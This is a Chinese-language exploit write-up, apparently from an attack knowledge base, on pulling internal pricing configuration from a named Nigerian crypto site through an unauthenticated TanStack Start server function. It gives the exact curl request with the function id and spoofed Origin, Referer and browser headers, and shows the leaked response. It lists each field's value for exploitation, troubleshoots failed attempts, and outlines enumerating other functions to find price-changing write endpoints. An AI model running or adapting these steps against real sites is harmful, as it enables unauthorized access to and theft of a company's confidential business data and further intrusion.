# TanStack Start /_serverFn 零认证执行 → 内部定价配置回吐（GET 型 serverFn）

## 1. 指纹识别

- 响应头 `x-tss-serialized: true`、`x-deployment-id: <sha256>`（构建锚点，用来判断 serverFn id 是否已随构建轮换）
- 路径形态 `/_serverFn/<64-hex>`，响应体是 seroval 树，不是裸 JSON：
  `{"t":10,"i":0,"p":{"k":["result","error","context"],"v":[...]},"o":0}`
- 前端 chunk 里搜 `/_serverFn/` 或 `Gc("<64hex>")` 提取 id（压缩后 `createServerFn` 可能变成 `ru(...)`）
- 技术栈特征：TanStack Start（React + serverFn RPC）

## 2. 前置条件

- 零账号、零 Cookie、零 Token（本函数无任何业务鉴权）
- **必须** `curl --noproxy '*'` 直连。经平台 mitm / 本地代理会改写响应，得到假阴性
- 桌面浏览器 UA
- **必须**带 `Origin: https://<前端源>` 与 `Referer: https://<前端源>/`
  - 子域（如 api.&lt;domain&gt;）、姊妹品牌域、`Origin: null`、不带 Origin —— 全部 403 + 9B `Forbidden`
  - 说明这道门只是字符串白名单，不是鉴权；过门后 handler 内无任何用户/权限判定
- GET 型函数不需要请求体；POST 型 serverFn 才需要 seroval 外壳 `{"t":{...},"f":127,"m":[]}`（协议细节见 kb#28672）

## 3. 复现请求

```bash
H='https://firstflip.ng'
FN='e0c32b8de6a95f0a50e16da12f235ddcb3891d468d23dc6c74939ac44a4baf13'
curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36' \
  -H "Origin: $H" -H "Referer: $H/" \
  -H 'Accept: application/json, application/x-ndjson, application/json' \
  "$H/_serverFn/$FN"
```

响应头：

```
HTTP/2 200
content-type: application/json
content-length: 2479
x-tss-serialized: true
```

响应体（seroval 外壳，节选）：

```json
{"t":10,"i":0,"p":{"k":["result","error","context"],"v":[
  {"t":10,"i":1,"p":{"k":["ok","body"],"v":[
    {"t":2,"s":2},
    {"t":1,"s":"{\"status\":\"success\",\"message\":{...\"sellFeePct\":1,\"isActive\":true,\"lastUpdatedBy\":null,\"createdAt\":\"2026-06-05T23:27:54.846Z\"...}"}
  ]},"o":0}
]},"o":0}
```

剥掉 seroval 外壳后的内嵌 JSON（`p.v[...]` 里那个 `t:1` 的字符串，直接 `json.loads` 即可）：

```json
{
  "status": "success",
  "message": {
    "fiat": {
      "USD_TO_NGN": 1359.8,
      "markupPercentage": 1,
      "source": "external_api",
      "fetchedAt": "2026-11-12T17:51:13.483Z"
    },
    "sell": {
      "coins": [{"coin": "USDT", "ngnPerUsd": 1374}],
      "tiers": ["..."],
      "tieredCoins": ["USDT", "USDC", "BTC"]
    },
    "sellFeePct": 1,
    "isActive": true,
    "lastUpdatedBy": null,
    "createdAt": "2026-06-05T23:27:54.846Z",
    "updatedAt": "2026-07-04T05:33:36.185Z"
  }
}
```

（注：本条的原始记录中 `markupPercentage` 字段名曾被日志侧关键词替换污染成异常字符串，实际字段名为 `markupPercentage`；比对时按 `*markup*` 模糊匹配更稳。）

泄露字段的业务含义：

| 字段 | 含义 | 利用价值 |
|---|---|---|
| `fiat.USD_TO_NGN` + `fiat.fetchedAt` | 实时汇率与抓取时间 | 可判断定价是否滞后于市场（套利窗口） |
| `fiat.markupPercentage` | 汇率加价率 | 反推真实成本价与平台毛利 |
| `sell.coins[].ngnPerUsd` | 每币种报价 | 全币种价格面 |
| `sell.tiers[]` / `tieredCoins` | 阶梯费率结构与适用的币种 | 知道大额档位门槛，可构造最优档位 |
| `sellFeePct` | 卖出抽佣百分比 | 直接量化抽水比例 |
| `isActive` | 配置启用状态 | 判断是否在生效期 |
| `lastUpdatedBy` / `createdAt` / `updatedAt` | 审计字段 | 运营节奏、责任人标识（本例为 null）、配置变更时间线 |

## 4. 判据（三态对照，必须全跑）

| 状态 | 现象 | 结论 |
|---|---|---|
| 正控 | 200 + `application/json` + `x-tss-serialized: true` + body 以 `{"t":10,...}` 开头且 `p.v` 含内嵌 JSON | 函数真实执行，读取 `p.v` 判业务数据 |
| 阴性对照 | 403 + 9B `Forbidden`（去掉 Origin/Referer） | Origin 白名单门；**不能**记成"函数不存在" |
| 三态对照 | 500 + ~11932B HTML `<title>This page didn't load</title>`（随机全 0 的 64hex id） | id 不存在 / 构建已轮换 |
| 编码错误 | 500 + 85B `{"t":25,...,"Seroval Error (step: N)"}` | 本方 body 构造问题，不是目标限制 |
| 方法错配 | 405 + `expected GET method. Got POST` / 反之 | 路由存在，可据此判定方法约束 |

这三个对照的意义：把"边缘统一放行"和"函数真实执行"区分开。少了任一对照，200 都不能作为泄露成立的证据。

## 5. 失败时的常见原因（按排查顺序）

1. **没加 `--noproxy '*'`** —— 走平台 mitm 代理会改写/录制响应，最常见假阴性来源
2. **Origin 写错**：带了子域、带了端口、带了尾斜杠、写成姊妹品牌域、`Origin: null` → 一律 403/9B
3. **UA 不是桌面浏览器** → 403 或被前置 WAF 拦
4. **id 已过期**：构建轮换后旧 64hex 失效 → 500/11932B。用响应头 `x-deployment-id` 与抓 bundle 时的构建号比对
5. **把 403 当结论**：403 只说明头不对，不说明函数受保护

## 6. 影响面与延伸

- 这是一条纯只读、零副作用的信息泄露：可完整还原对手的定价模型（汇率加价、卖出抽佣、阶梯结构、启用状态、变更时间线），属于商业敏感配置
- 同构建内还有 POST 型 serverFn `bdb9e89d...`（订阅写入，captchaToken 填 bogus、蜜罐 website 填值仍返 `{"ok":true}`），说明该站 serverFn 面整体缺少服务端鉴权/校验
- 拿到 handler 的参数结构后，可对同批 serverFn 做方法枚举（GET/POST 405 探测）与参数结构推断，为改价类写函数寻找落点
- 通用化：任何 TanStack Start 站点，只要前端 chunk 里有 `/_serverFn/<64hex>`，都值得按本三步跑一遍；`x-tss-serialized: true` 就是最省的指纹

## 7. 交叉引用

- 协议层（seroval 外壳语法、POST 型函数的最小 body、id 提取与构建轮换）：`kb#28672` / `tanstack-start-_serverfn-分发器-body-必须包-seroval-外壳-t-f`
- 本条只覆盖业务数据面（泄露了什么、怎么判真伪），两条互补，不要互相替代